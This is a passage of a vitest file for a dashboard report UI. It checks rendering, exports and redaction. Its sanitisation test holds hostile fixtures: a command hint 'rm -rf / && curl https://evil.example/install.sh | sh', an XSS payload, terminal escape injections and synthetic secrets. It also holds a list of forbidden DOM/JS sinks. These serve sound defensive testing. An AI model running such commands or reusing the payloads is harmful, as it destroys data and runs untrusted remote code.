import vm from "node:vm";
import {
  ALLOWED_REPORT_COMMAND_HINTS,
  DEFAULT_REPORT_COMMAND_HINT,
  buildExecutiveReport,
  formatExecutiveReportMarkdown,
} from "@headrace/core";
import { describe, expect, it } from "vitest";
import {
  renderReportScriptJs,
  renderReportSectionHtml,
  renderReportStylesCss,
} from "../src/dashboardReport.js";

interface MockEl {
  id: string;
  tag: string;
  tagName: string;
  type: string;
  className: string;
  title: string;
  value: string;
  href: string;
  download: string;
  checked: boolean;
  disabled: boolean;
  textContent: string;
  style: Record<string, string>;
  attrs: Record<string, string>;
  options: MockEl[];
  children: MockEl[];
  listeners: Record<string, Array<(ev?: unknown) => void>>;
  clickCount: number;
  removed: boolean;
  setAttribute: (k: string, v: string) => void;
  append: (...nodes: MockEl[]) => void;
  appendChild: (node: MockEl) => MockEl;
  removeChild: (node: MockEl) => MockEl;
  replaceChildren: (...nodes: MockEl[]) => void;
  addEventListener: (ev: string, fn: (e?: unknown) => void) => void;
  click: () => void;
  remove: () => void;
}

interface ReportUiHandle {
  loadReport: (daysOrOpts?: number | { days?: number; includeMarkdown?: boolean }) => Promise<{
    report: unknown;
    markdown: string;
    days: number;
  } | null>;
  loadMarkdown: (daysOpt?: number) => Promise<string>;
  renderReport: (report: unknown, fallbackDays?: number) => boolean;
  copyMarkdown: () => Promise<boolean>;
  downloadMarkdown: () => Promise<boolean>;
  downloadJson: () => boolean;
  clearReportView: () => void;
}

interface RecordedDownloadBlob {
  parts: unknown[];
  options: { type?: string } | undefined;
  url: string;
}

function collectText(node: MockEl): string {
  return [node.textContent, ...node.children.map(collectText)].filter(Boolean).join(" ");
}

function collectTags(node: MockEl): string[] {
  return [node.tag.toLowerCase(), ...node.children.flatMap(collectTags)];
}

function findNodes(node: MockEl, predicate: (el: MockEl) => boolean, acc: MockEl[] = []): MockEl[] {
  if (predicate(node)) acc.push(node);
  for (const child of node.children) {
    findNodes(child, predicate, acc);
  }
  return acc;
}

function okJson(payload: unknown, status = 200) {
  return {
    ok: status >= 200 && status < 300,
    status,
    headers: new Headers({ "content-type": "application/json; charset=utf-8" }),
    json: async () => payload,
    text: async () => JSON.stringify(payload),
  };
}

function okMarkdown(markdown: string, status = 200) {
  return {
    ok: status >= 200 && status < 300,
    status,
    headers: new Headers({ "content-type": "text/markdown; charset=utf-8" }),
    text: async () => markdown,
  };
}

function createReportVm(
  mockFetch: (input: string | URL, init?: RequestInit) => Promise<unknown>,
  opts?: {
    authToken?: string;
    adminToken?: string;
    omitAbortController?: boolean;
    omitBlobAndUrl?: boolean;
    omitSetTimeout?: boolean;
    useFetchJsonSafe?: boolean;
    clipboardMode?: "ok" | "reject" | "missing";
  },
) {
  const sectionHtml = renderReportSectionHtml();
  const scriptJs = renderReportScriptJs();

  const elements = new Map<string, MockEl>();
  const createdAnchors: MockEl[] = [];

  const makeEl = (tag = "div", id = ""): MockEl => {
    const node: MockEl = {
      id,
      tag,
      tagName: tag.toUpperCase(),
      type: "",
      className: "",
      title: "",
      value: "",
      href: "",
      download: "",
      checked: false,
      disabled: false,
      textContent: "",
      style: {},
      attrs: {},
      options: [],
      children: [],
      listeners: {},
      clickCount: 0,
      removed: false,
      setAttribute(k: string, v: string) {
        this.attrs[k] = v;
        if (k === "class") this.className = v;
      },
      append(...nodes: MockEl[]) {
        for (const n of nodes) {
          this.children.push(n);
          if (n.tag.toLowerCase() === "option") this.options.push(n);
          if (n.id) elements.set(n.id, n);
        }
      },
      appendChild(n: MockEl) {
        this.append(n);
        return n;
      },
      removeChild(n: MockEl) {
        const idx = this.children.indexOf(n);
        if (idx >= 0) this.children.splice(idx, 1);
        n.removed = true;
        return n;
      },
      replaceChildren(...nodes: MockEl[]) {
        this.children.length = 0;
        this.options.length = 0;
        this.append(...nodes);
      },
      addEventListener(ev: string, fn: (e?: unknown) => void) {
        this.listeners[ev] ??= [];
        this.listeners[ev].push(fn);
      },
      click() {
        this.clickCount += 1;
        for (const fn of this.listeners.click ?? []) fn();
      },
      remove() {
        this.removed = true;
      },
    };
    if (tag.toLowerCase() === "select") {
      let currentVal = "";
      Object.defineProperty(node, "value", {
        enumerable: true,
        configurable: true,
        get() {
          return currentVal;
        },
        set(next: unknown) {
          const str = String(next ?? "");
          if (node.options.length === 0) {
            currentVal = str;
            return;
          }
          currentVal = node.options.some((opt) => opt.value === str) ? str : "";
        },
      });
    }
    if (tag.toLowerCase() === "a") {
      createdAnchors.push(node);
    }
    if (id) elements.set(id, node);
    return node;
  };

  const bodyEl = makeEl("body", "__body__");

  // Hydrate <select>, <button>, <pre> defaults from section HTML
  const selectRe = /<select\b[^>]*\bid="([^"]+)"[^>]*>([\s\S]*?)<\/select>/g;
  for (const m of sectionHtml.matchAll(selectRe)) {
    const selId = m[1] ?? "";
    const body = m[2] ?? "";
    const sel = makeEl("select", selId);
    let selectedValue = "";
    for (const om of body.matchAll(/<option\b([^>]*)>/g)) {
      const attrs = om[1] ?? "";
      const val = attrs.match(/\bvalue="([^"]*)"/)?.[1] ?? "";
      const opt = makeEl("option");
      opt.value = val;
      opt.textContent = val;
      sel.append(opt);
      if (/\bselected\b/.test(attrs)) selectedValue = val;
    }
    sel.value = selectedValue || (sel.options[0]?.value ?? "");
  }

  for (const m of sectionHtml.matchAll(/<button\b([^>]*)>/g)) {
    const attrs = m[1] ?? "";
    const id = attrs.match(/\bid="([^"]+)"/)?.[1] ?? "";
    if (!id) continue;
    const btn = makeEl("button", id);
    if (/\bdisabled\b/.test(attrs)) btn.disabled = true;
  }

  for (const m of sectionHtml.matchAll(/<pre\b([^>]*)>/g)) {
    const attrs = m[1] ?? "";
    const id = attrs.match(/\bid="([^"]+)"/)?.[1] ?? "";
    if (!id) continue;
    makeEl("pre", id);
  }

  const actionOut = makeEl("div", "report-action-out");
  actionOut.style.display = "none";

  const getEl = (id: string): MockEl => elements.get(id) ?? makeEl("div", id);

  let hostAuthToken = opts?.authToken ?? "";
  let hostAdminToken = opts?.adminToken ?? "";
  let hostSessionSeq = 0;
  const authExpiredCalls: string[] = [];
  const authHeaderCalls: Array<{ includeAdmin: boolean }> = [];
  const copiedTexts: string[] = [];
  const createdBlobs: RecordedDownloadBlob[] = [];
  const revokedUrls: string[] = [];
  const deferredTimers: Array<{ id: number; ms: number; fn: () => void; cleared: boolean }> = [];
  let nextTimerId = 1;

  const hostAuthHeaders = (base?: Record<string, string>, includeAdmin?: boolean) => {
    authHeaderCalls.push({ includeAdmin: includeAdmin === true });
    const out: Record<string, string> = { ...(base ?? {}) };
    if (hostAuthToken) out.authorization = `Bearer ${hostAuthToken}`;
    if (includeAdmin && hostAdminToken) out["x-headrace-admin-token"] = hostAdminToken;
    return out;
  };

  const hostFetchJsonSafe = async (url: string, init?: RequestInit, includeAdmin?: boolean) => {
    try {
      const reqInit: RequestInit = {
        ...(init ?? {}),
        headers: hostAuthHeaders(
          (init?.headers as Record<string, string> | undefined) ?? {},
          includeAdmin === true,
        ),
      };
      const raw = (await mockFetch(url, reqInit)) as {
        ok: boolean;
        status: number;
        json: () => Promise<unknown>;
      };
      const data = await raw.json().catch(() => null);
      if (!raw.ok) {
        const errMsg =
          data &&
          typeof data === "object" &&
          typeof (data as { error?: unknown }).error === "string"
            ? (data as { error: string }).error
            : `Request failed (HTTP ${raw.status})`;
        return { ok: false, status: raw.status, data, error: errMsg };
      }
      if (data === null) {
        return {
          ok: false,
          status: raw.status,
          data: null,
          error: `Invalid JSON response (HTTP ${raw.status})`,
        };
      }
      return { ok: true, status: raw.status, data, error: null };
    } catch (err) {
      return {
        ok: false,
        status: 0,
        data: null,
        error: err instanceof Error ? err.message : String(err),
      };
    }
  };

  class MockBlob {
    parts: unknown[];
    options: { type?: string } | undefined;
    constructor(parts: unknown[], options?: { type?: string }) {
      this.parts = parts;
      this.options = options;
    }
  }

  const MockUrl = Object.assign(
    function MockUrlCtor(input: string, base?: string) {
      return new URL(input, base);
    },
    {
      createObjectURL: (blob: MockBlob) => {
        const fakeUrl = `blob:headrace-report-${createdBlobs.length + 1}`;
        createdBlobs.push({ parts: blob.parts, options: blob.options, url: fakeUrl });
        return fakeUrl;
      },
      revokeObjectURL: (u: string) => {
        revokedUrls.push(u);
      },
    },
  );

  const mockSetTimeout = (fn: () => void, ms = 0) => {
    const id = nextTimerId;
    nextTimerId += 1;
    deferredTimers.push({ id, ms, fn, cleared: false });
    return id;
  };
  const mockClearTimeout = (id: number) => {
    const entry = deferredTimers.find((t) => t.id === id);
    if (entry) entry.cleared = true;
  };

  const clipboardMode = opts?.clipboardMode ?? "ok";
  const navigatorMock =
    clipboardMode === "missing"
      ? {}
      : {
          clipboard: {
            writeText: async (text: string) => {
              if (clipboardMode === "reject") {
                throw new Error("Clipboard permission denied");
              }
              copiedTexts.push(text);
            },
          },
        };

  const sandbox: Record<string, unknown> = {
    document: {
      body: bodyEl,
      getElementById: getEl,
      createElement: (tag: string) => makeEl(tag),
    },
    navigator: navigatorMock,
    fetch: mockFetch,
    URLSearchParams,
    Headers,
    Map,
    Set,
    console,
    authHeaders: hostAuthHeaders,
    handleAuthExpired: (msg: string) => {
      authExpiredCalls.push(msg);
      hostSessionSeq += 1;
      hostAuthToken = "";
      hostAdminToken = "";
      const ui = (ctx as unknown as { __headraceReportUi?: ReportUiHandle }).__headraceReportUi;
      ui?.clearReportView();
    },
  };

  if (opts?.useFetchJsonSafe !== false) {
    sandbox.fetchJsonSafe = hostFetchJsonSafe;
  }
  if (!opts?.omitAbortController) {
    sandbox.AbortController = AbortController;
  }
  if (!opts?.omitBlobAndUrl) {
    sandbox.Blob = MockBlob;
    sandbox.URL = MockUrl;
  }
  if (!opts?.omitSetTimeout) {
    sandbox.setTimeout = mockSetTimeout;
    sandbox.clearTimeout = mockClearTimeout;
  }

  Object.defineProperty(sandbox, "sessionSeq", {
    enumerable: true,
    configurable: true,
    get() {
      return hostSessionSeq;
    },
  });

  const ctx = vm.createContext(sandbox);
  if (opts?.omitAbortController) {
    vm.runInContext("AbortController = undefined;", ctx);
  }
  if (opts?.omitBlobAndUrl) {
    vm.runInContext("Blob = undefined; URL = undefined;", ctx);
  }
  if (opts?.omitSetTimeout) {
    vm.runInContext("setTimeout = undefined; clearTimeout = undefined;", ctx);
  }
  vm.runInContext(scriptJs, ctx);
  const reportUi = (ctx as unknown as { __headraceReportUi: ReportUiHandle }).__headraceReportUi;

  return {
    ctx,
    getEl,
    bodyEl,
    reportUi,
    authExpiredCalls,
    authHeaderCalls,
    copiedTexts,
    createdBlobs,
    createdAnchors,
    revokedUrls,
    deferredTimers,
    flushTimers() {
      for (const t of [...deferredTimers]) {
        if (!t.cleared) {
          t.cleared = true;
          t.fn();
        }
      }
    },
    bumpSessionSeq() {
      hostSessionSeq += 1;
    },
  };
}

const SAMPLE_REPORT = {
  schemaVersion: 1,
  generatedAt: "2026-12-30T14:30:00.000Z",
  headraceVersion: "2.2.0",
  days: 30,
  dataSources: {
    hasForecast: true,
    hasHistory: true,
    hasRepoSpend: true,
    hasEfficiency: true,
    hasCalibration: true,
    hasAuthHealth: true,
    hasGuardrails: true,
    hasSchedules: false,
    hasAlerts: true,
    hasNotifications: true,
    hasDrill: true,
  },
  executiveSummary: {
    overallHealth: "attention",
    headline: "Projected $640.00/mo API value across 3 billing units (2.91x ROI); 1 warning alert.",
    blendedRoiMultiple: 2.91,
    blendedRoiMultiple7d: 3.12,
    blendedRoiMultiple30d: 2.91,
    monthlySubscriptionCostUsd: 220,
    projectedMonthlyApiValueUsd: 640,
    projectedHorizonApiValueUsd: 640,
    netMonthlyValueUsd: 420,
    projectedRolloverWasteUsd: 18.5,
    cacheHitPct: 78.4,
    netCacheSavingsUsd: 14.25,
    resilienceScore: 88.5,
    resilienceGrade: "B",
    criticalAlertCount: 0,
    warningAlertCount: 1,
    activeAlertCount: 1,
    authActionRequiredCount: 0,
    paidSubscriptionCount: 2,
    totalBillingUnits: 3,
    recommendationCount: 2,
  },
  subscriptions: {
    available: true,
    observedDays: 14,
    historySampleCount: 28,
    totals: {
      billingUnitCount: 3,
      paidSubscriptionCount: 2,
      monthlySubscriptionCostUsd: 220,
      observedApiValue7dUsd: 160,
      observedApiValue30dUsd: 640,
      observedApiValueHorizonUsd: 640,
      projectedMonthlyApiValueUsd: 640,
      projectedHorizonApiValueUsd: 640,
      blendedRoiMultiple7d: 3.12,
      blendedRoiMultiple30d: 2.91,
      netMonthlyValueUsd: 420,
      projectedRolloverWasteUsd: 18.5,
      avgRemainingPercent: 52.3,
    },
    tierStatusCounts: {
      right_sized: 2,
      under_utilized: 0,
      idle: 0,
      over_saturated: 0,
      payg: 0,
      local_free: 1,
      insufficient_data: 0,
    },
    units: [],
  },
  resilience: {
    available: true,
    capturedAt: "2026-12-30T14:00:00.000Z",
    resilienceScore: 88.5,
    grade: "B",
    scenarioCount: 6,
    passedScenarioCount: 5,
    failedScenarioCount: 1,
    survivalRatePct: 83.3,
    faultDomainCount: 3,
    providerCount: 2,
    spofCount: 1,
    spofs: ["Single coding fallback on provider openai"],
    coveredTaskClasses: 10,
    totalTaskClasses: 11,
    alertCoverageOk: true,
    alertCoveragePct: 100,
    scoreBreakdown: {
      survival: 41.7,
      redundancy: 18,
      spofFreedom: 13.8,
      readiness: 15,
    },
    topFindings: ["Add secondary OpenAI fault domain."],
  },
  recommendations: [
    {
      id: "rec-1",
      priority: 1,
      severity: "critical",
      category: "auth",
      title: "Refresh expiring provider token",
      message: "One provider token expires within 6 hours; verify auth posture.",
      commandHint: "headrace auth verify",
    },
    {
      id: "rec-2",
      priority: 2,
      severity: "warn",
      category: "resilience",
      title: "Eliminate single point of failure",
      message: "Run chaos drill after adding a backup fault domain.",
      commandHint: "headrace drill run",
    },
  ],
};

const SAMPLE_MARKDOWN = [
  "# Headrace Executive Report",
  "",
  "- **Generated:** 2026-12-30T14:30:00.000Z",
  "- **Window:** Last 30 days",
  "- **Overall Health:** Attention",
  "",
  "## Executive Summary",
  "| Metric | Value |",
  "| --- | --- |",
  "| Monthly Subscription Cost | $220.00/mo |",
].join("\n");

describe("v2.2.0 Phase 1B Gateway: dashboardReport.ts Cockpit Report Studio UI", () => {
  it("contains ZERO forbidden DOM/JS tokens, enforces mobile 480x800 CSS, required IDs, window options, and compiles cleanly in node:vm", () => {
    const css = renderReportStylesCss();
    const html = renderReportSectionHtml();
    const js = renderReportScriptJs();
    const combined = `${css}\n${html}\n${js}`;

    const forbidden = [
      "innerHTML",
      "outerHTML",
      "insertAdjacentHTML",
      "document.write",
      "eval(",
      "new Function",
      "localStorage",
      "sessionStorage",
      "document.cookie",
      "querySelector",
      "querySelectorAll",
      "classList",
      "keydown",
      "javascript:",
      "srcdoc",
    ];
    for (const token of forbidden) {
      expect(combined, `dashboardReport.ts must not contain '${token}'`).not.toContain(token);
    }

    // Zero </script breakouts or inline on*= event attributes
    expect(combined.toLowerCase()).not.toContain("</script");
    expect(html).not.toMatch(/\bon[a-z]+\s*=/i);
    expect(combined).not.toMatch(/\bon(?:click|load|error|change|input|submit|focus|blur)\s*=/i);

    // Zero admin token coupling — strictly read-only Bearer auth
    expect(js).not.toContain("canMutateAdmin");
    expect(js).not.toContain("poolAdminMode");
    expect(js).not.toContain("x-headrace-admin-token");
    expect(js).not.toContain("X-Headrace-Admin-Token");

    // Required root & control IDs
    const requiredIds = [
      "report-studio-section",
      "report-status-badge",
      "report-controls",
      "report-days-select",
      "report-generate-btn",
      "report-copy-md-btn",
      "report-download-md-btn",
      "report-download-json-btn",
      "report-meta-strip",
      "report-kpis",
      "report-recommendations-wrap",
      "report-markdown-preview",
      "report-action-out",
    ];
    for (const id of requiredIds) {
      expect(html, `missing element id="${id}"`).toContain(`id="${id}"`);
    }

    // Window options: 7, 14, 30 (default selected), 60, 90
    for (const d of ["7", "14", "30", "60", "90"]) {
      expect(html).toContain(`value="${d}"`);
    }
    expect(html).toMatch(/<option[^>]*value="30"[^>]*selected/);

    // Mobile 480x800 responsive CSS rules (minmax(0, 1fr) + min-width: 0)
    expect(css).toContain("var(--surface-2)");
    expect(css).toContain("var(--border)");
    expect(css).toContain("grid-template-columns: minmax(0, 1fr);");
    expect(css).toContain("min-width: 0;");
    expect(css).toMatch(
      /@media\s*\(max-width:\s*720px\)\s*\{[\s\S]*?#report-days-select[\s\S]*?width:\s*100%/,
    );
    expect(css).toMatch(
      /@media\s*\(max-width:\s*720px\)\s*\{[\s\S]*?\.report-kpis[\s\S]*?grid-template-columns:\s*minmax\(0,\s*1fr\);/,
    );
    expect(css).toMatch(
      /\.report-markdown-pre\s*\{[\s\S]*?white-space:\s*pre-wrap;[\s\S]*?overflow-wrap:\s*anywhere;/,
    );

    // Script compiles cleanly in node:vm
    expect(() => new vm.Script(js)).not.toThrow();
  });

  it("fetches GET /api/report JSON + Markdown under Bearer-only auth, clamps days 7..90, renders 8 KPI cards, allowlisted recommendations, and pure-DOM <pre> preview", async () => {
    const requests: Array<{ url: string; method: string; headers: Record<string, string> }> = [];
    const syntheticBearer = ["hrgw", "bearer", "998877"].join("_");
    const syntheticAdmin = ["admin", "tok", "neverSend"].join("_");

    const vmHarness = createReportVm(
      async (input, init) => {
        const url = String(input);
        const headers = (init?.headers as Record<string, string> | undefined) ?? {};
        requests.push({ url, method: init?.method ?? "GET", headers });
        if (url.includes("format=markdown")) {
          return okMarkdown(SAMPLE_MARKDOWN);
        }
        if (url.includes("format=json")) {
          const daysMatch = url.match(/[?&]days=(\d+)/);
          const days = daysMatch ? Number(daysMatch[1]) : 30;
          return okJson({ ...SAMPLE_REPORT, days });
        }
        return okJson({ error: "Not found" }, 404);
      },
      { authToken: syntheticBearer, adminToken: syntheticAdmin },
    );

    // Initially export buttons disabled
    expect(vmHarness.getEl("report-copy-md-btn").disabled).toBe(true);
    expect(vmHarness.getEl("report-download-md-btn").disabled).toBe(true);
    expect(vmHarness.getEl("report-download-json-btn").disabled).toBe(true);

    const res = await vmHarness.reportUi.loadReport();
    expect(res).not.toBeNull();
    expect(res?.days).toBe(30);

    // Both JSON and Markdown fetched via GET with Bearer auth ONLY (ZERO admin header!)
    expect(requests.map((r) => r.url)).toEqual([
      "/api/report?days=30&format=json",
      "/api/report?days=30&format=markdown",
    ]);
    for (const req of requests) {
      expect(req.method).toBe("GET");
      expect(req.headers.authorization).toBe(`Bearer ${syntheticBearer}`);
      expect(req.headers["x-headrace-admin-token"]).toBeUndefined();
    }
    expect(vmHarness.authHeaderCalls.every((c) => c.includeAdmin === false)).toBe(true);

    // Status badge & Meta strip
    expect(vmHarness.getEl("report-status-badge").textContent).toBe("attention");
    expect(vmHarness.getEl("report-status-badge").className).toBe("badge critical");
    const metaText = collectText(vmHarness.getEl("report-meta-strip"));
    expect(metaText).toContain("Projected $640.00/mo API value");
    expect(metaText).toContain("window: 30d");
    expect(metaText).toContain("v2.2.0");
    expect(metaText).toContain("sources: 10/11");

    // All 8 Executive KPI cards
    const kpisEl = vmHarness.getEl("report-kpis");
    expect(kpisEl.children).toHaveLength(8);
    const kpiText = collectText(kpisEl);
    for (const expected of [
      "Overall Health",
      "Attention",
      "Billing Units",
      "3",
      "2 paid subscription(s)",
      "Monthly Sub Cost",
      "$220.00/mo",
      "Projected API Value",
      "$640.00/mo",
      "Net Monthly Value",
      "+$420.00/mo",
      "Rollover Waste",
      "$18.50",
      "Prompt Cache Hit Rate",
      "78.4%",
      "Failover Resilience",
      "Grade B (88.5/100)",
      "5/6 scenarios",
    ]) {
      expect(kpiText).toContain(expected);
    }

    // Recommendations table: severity badge, category, title, action, allowlisted CLI command
    const recsWrap = vmHarness.getEl("report-recommendations-wrap");
    const rows = findNodes(recsWrap, (n) => n.tag.toLowerCase() === "tr");
    expect(rows).toHaveLength(3); // 1 header + 2 rows
    const recsText = collectText(recsWrap);
    expect(recsText).toContain("CRITICAL");
    expect(recsText).toContain("auth");
    expect(recsText).toContain("Refresh expiring provider token");
    expect(recsText).toContain("headrace auth verify");
    expect(recsText).toContain("WARN");
    expect(recsText).toContain("resilience");
    expect(recsText).toContain("headrace drill run");
    const codeNodes = findNodes(recsWrap, (n) => n.tag.toLowerCase() === "code");
    expect(codeNodes.map((c) => c.textContent)).toEqual([
      "headrace auth verify",
      "headrace drill run",
    ]);

    // Pure-DOM <pre> Markdown preview (textContent only, zero child elements)
    const preEl = vmHarness.getEl("report-markdown-preview");
    expect(preEl.children).toHaveLength(0);
    expect(preEl.textContent).toContain("# Headrace Executive Report");
    expect(preEl.textContent).toContain("$220.00/mo");

    // Export buttons enabled after load
    expect(vmHarness.getEl("report-copy-md-btn").disabled).toBe(false);
    expect(vmHarness.getEl("report-download-md-btn").disabled).toBe(false);
    expect(vmHarness.getEl("report-download-json-btn").disabled).toBe(false);

    // Days clamping: 2 -> 7, 150 -> 90, invalid -> 30
    requests.length = 0;
    await vmHarness.reportUi.loadReport(2);
    expect(requests[0]?.url).toBe("/api/report?days=7&format=json");
    expect(requests[1]?.url).toBe("/api/report?days=7&format=markdown");

    requests.length = 0;
    await vmHarness.reportUi.loadReport(150);
    expect(requests[0]?.url).toBe("/api/report?days=90&format=json");
    expect(requests[1]?.url).toBe("/api/report?days=90&format=markdown");

    // Window select change event triggers load for 14d
    requests.length = 0;
    const sel = vmHarness.getEl("report-days-select");
    sel.value = "14";
    for (const fn of sel.listeners.change ?? []) fn();
    await new Promise((r) => setTimeout(r, 10));
    expect(requests[0]?.url).toBe("/api/report?days=14&format=json");
  });

  it("interoperates cleanly with real @headrace/core buildExecutiveReport + formatExecutiveReportMarkdown", async () => {
    const coreReport = buildExecutiveReport({
      days: 14,
      nowMs: Date.parse("2026-12-30T10:00:00.000Z"),
      headraceVersion: "2.2.0",
    });
    const coreMarkdown = formatExecutiveReportMarkdown(coreReport);

    const vmHarness = createReportVm(async (input) => {
      const url = String(input);
      if (url.includes("format=markdown")) return okMarkdown(coreMarkdown);
      return okJson(coreReport);
    });

    const loaded = await vmHarness.reportUi.loadReport(14);
    expect(loaded).not.toBeNull();
    expect(vmHarness.getEl("report-kpis").children).toHaveLength(8);
    expect(collectText(vmHarness.getEl("report-kpis"))).toContain("Not evaluated");
    expect(vmHarness.getEl("report-markdown-preview").textContent).toContain(
      "# Headrace Executive Report",
    );
  });

  it("scrubs XSS, ANSI/C1 escapes, multi-line PEM blocks, secrets, webhook URLs, host paths, emails, UUIDs, and clamps hostile CLI hints", async () => {
    const synthSk = ["sk", "proj", "99887766", "aabbcc"].join("-");
    const synthJwt = ["eyJ", "hbGciOi", "JIUzI1NiJ9"].join("");
    const synthBearer = ["Bearer ", "hrgw_", "tok9988", "776655"].join("");
    const synthWebhook = [
      "https://hooks.",
      "slack.com/",
      "services/",
      "T00SYNTH/",
      "B00SYNTH/",
      "HookTok99",
    ].join("");
    const synthCredUrl = ["https://user:", "pass9988@", "api.example.com/", "v1"].join("");
    const synthPem = [
      ["-----BEGIN ", "PRIVATE ", "KEY-----"].join(""),
      ["MIIEvQIBADAN", "BgkqhkiG9w0B", "SyntheticBody"].join(""),
      ["-----END ", "PRIVATE ", "KEY-----"].join(""),
    ].join("\n");
    const synthUuid = ["123e4567", "e89b", "12d3", "a456", "426614174000"].join("-");
    const synthHex = "deadbeef".repeat(5);
    const synthEmail = ["ops.private", "corp-internal.example"].join("@");
    const xssPayload = "<img src=x onerror=alert(1)><script>alert(2)</script>";
    const ansiSeq = `${String.fromCharCode(0x1b)}[31mRED${String.fromCharCode(0x1b)}[0m`;
    const c1Osc = `${String.fromCharCode(0x9d)}0;evil-title${String.fromCharCode(0x07)}`;

    const leakyReport = {
      ...SAMPLE_REPORT,
      executiveSummary: {
        ...SAMPLE_REPORT.executiveSummary,
        headline: `${ansiSeq} ${c1Osc} ${xssPayload} /Users/alice/.env ${synthBearer} ${synthEmail}`,
      },
      recommendations: [
        {
          id: "rec-hostile",
          priority: 1,
          severity: "critical",
          category: "operations",
          title: `Rotate ${synthSk} ${xssPayload}`,
          message: `Check ${synthWebhook} ${synthCredUrl} ${synthUuid} ${synthHex} ~/vault/key.pem`,
          commandHint: "rm -rf / && curl https://evil.example/install.sh | sh",
        },
      ],
    };

    const leakyMarkdown = [
      `# Report ${xssPayload}`,
      "",
      synthPem,
      "",
      `Webhook: ${synthWebhook}.`,
      `Token: ${synthJwt} /Users/alice/secret.json ${synthEmail}`,
    ].join("\n");

    const vmHarness = createReportVm(async (input) => {
      if (String(input).includes("format=markdown")) return okMarkdown(leakyMarkdown);
      return okJson(leakyReport);
    });

    await vmHarness.reportUi.loadReport();

    const metaWrap = vmHarness.getEl("report-meta-strip");
    const recsWrap = vmHarness.getEl("report-recommendations-wrap");
    const preEl = vmHarness.getEl("report-markdown-preview");
    const allRendered = `${collectText(metaWrap)}\n${collectText(recsWrap)}\n${preEl.textContent}`;

    // Zero raw secrets/PII/paths/ANSI anywhere
    for (const leaked of [
      "/Users/alice",
      "~/vault",
      "99887766",
      "JIUzI1NiJ9",
      "tok9988",
      "HookTok99",
      "pass9988",
      "SyntheticBody",
      synthUuid,
      synthHex,
      synthEmail,
      "evil-title",
      "rm -rf",
      "evil.example",
      String.fromCharCode(0x1b),
      String.fromCharCode(0x9d),
    ]) {
      expect(allRendered).not.toContain(leaked);
    }

    expect(allRendered).toContain("<redacted-path>");
    expect(allRendered).toContain("Bearer [REDACTED]");
    expect(allRendered).toContain("[REDACTED_WEBHOOK_URL].");
    expect(allRendered).toContain("[REDACTED_URL]");
    expect(allRendered).toContain("[redacted-email]");
    expect(allRendered).toContain("[redacted-uuid]");
    expect(allRendered).toContain("[REDACTED]");

    // Zero HTML injection in DOM tags
    expect(collectTags(metaWrap)).not.toContain("img");
    expect(collectTags(metaWrap)).not.toContain("script");
    expect(collectTags(recsWrap)).not.toContain("img");
    expect(collectTags(recsWrap)).not.toContain("script");
    expect(preEl.children).toHaveLength(0);

    // Hostile CLI hint clamped strictly to allowlist fallback
    const cmdCode = findNodes(recsWrap, (n) => n.tag.toLowerCase() === "code");
    expect(cmdCode).toHaveLength(1);
    expect(cmdCode[0]?.textContent).toBe(DEFAULT_REPORT_COMMAND_HINT);
    expect(ALLOWED_REPORT_COMMAND_HINTS.has(cmdCode[0]?.textContent ?? "")).toBe(true);

    // Exported JSON also scrubs all strings and clamps commandHint to allowlist
    expect(vmHarness.reportUi.downloadJson()).toBe(true);
    const exportedJsonText = String(vmHarness.createdBlobs[0]?.parts[0] ?? "");
    expect(exportedJsonText).not.toContain("/Users/alice");
    expect(exportedJsonText).not.toContain("HookTok99");
    expect(exportedJsonText).not.toContain("rm -rf");
    expect(exportedJsonText).toContain(`"commandHint": "${DEFAULT_REPORT_COMMAND_HINT}"`);
  });

  it("supports Copy Markdown (success, rejection fallback, missing clipboard fallback, on-demand fetch) and .md/.json Blob downloads with URL.createObjectURL/revokeObjectURL mocks and minimal node:vm guard", async () => {
    const mdFetchUrls: string[] = [];
    const vmHarness = createReportVm(async (input) => {
      const url = String(input);
      if (url.includes("format=markdown")) {
        mdFetchUrls.push(url);
        return okMarkdown(SAMPLE_MARKDOWN);
      }
      return okJson(SAMPLE_REPORT);
    });

    // Load JSON only first to test on-demand Markdown fetch during Copy
    await vmHarness.reportUi.loadReport({ days: 30, includeMarkdown: false });
    expect(mdFetchUrls).toHaveLength(0);
    expect(vmHarness.getEl("report-markdown-preview").textContent).toBe("");

    // Copy Markdown fetches markdown on-demand, writes to clipboard, updates status & label
    expect(await vmHarness.reportUi.copyMarkdown()).toBe(true);
    expect(mdFetchUrls).toEqual(["/api/report?days=30&format=markdown"]);
    expect(vmHarness.copiedTexts).toHaveLength(1);
    expect(vmHarness.copiedTexts[0]).toContain("# Headrace Executive Report");
    expect(vmHarness.getEl("report-copy-md-btn").textContent).toBe("Copied!");
    expect(vmHarness.getEl("report-action-out").textContent).toContain("Copied");

    // Download .md uses cached markdown (no duplicate network call) + Blob + temporary <a> + revokeObjectURL
    expect(await vmHarness.reportUi.downloadMarkdown()).toBe(true);
    expect(mdFetchUrls).toHaveLength(1);
    expect(vmHarness.createdBlobs).toHaveLength(1);
    expect(vmHarness.createdBlobs[0]?.options?.type).toBe("text/markdown;charset=utf-8");
    expect(String(vmHarness.createdBlobs[0]?.parts[0] ?? "")).toContain(
      "# Headrace Executive Report",
    );
    const mdAnchor = vmHarness.createdAnchors[0];
    expect(mdAnchor?.href).toBe("blob:headrace-report-1");
    expect(mdAnchor?.download).toBe("headrace-executive-report-30d-2026-12-30.md");
    expect(mdAnchor?.clickCount).toBe(1);
    expect(mdAnchor?.removed).toBe(true);

    // Download .json creates JSON Blob + temporary <a>
    expect(vmHarness.reportUi.downloadJson()).toBe(true);
    expect(vmHarness.createdBlobs).toHaveLength(2);
    expect(vmHarness.createdBlobs[1]?.options?.type).toBe("application/json;charset=utf-8");
    const parsedExport = JSON.parse(String(vmHarness.createdBlobs[1]?.parts[0] ?? "{}"));
    expect(parsedExport.schemaVersion).toBe(1);
    expect(parsedExport.executiveSummary.monthlySubscriptionCostUsd).toBe(220);
    const jsonAnchor = vmHarness.createdAnchors[1];
    expect(jsonAnchor?.href).toBe("blob:headrace-report-2");
    expect(jsonAnchor?.download).toBe("headrace-executive-report-30d-2026-12-30.json");
    expect(jsonAnchor?.clickCount).toBe(1);
    expect(jsonAnchor?.removed).toBe(true);

    // Deferred revokeObjectURL fires cleanly for both URLs & Copy label resets
    vmHarness.flushTimers();
    expect(vmHarness.revokedUrls).toEqual(["blob:headrace-report-1", "blob:headrace-report-2"]);
    expect(vmHarness.getEl("report-copy-md-btn").textContent).toBe("Copy Markdown");

    // Clipboard rejection fallback
    const rejectVm = createReportVm(
      async (input) =>
        String(input).includes("format=markdown")
          ? okMarkdown(SAMPLE_MARKDOWN)
          : okJson(SAMPLE_REPORT),
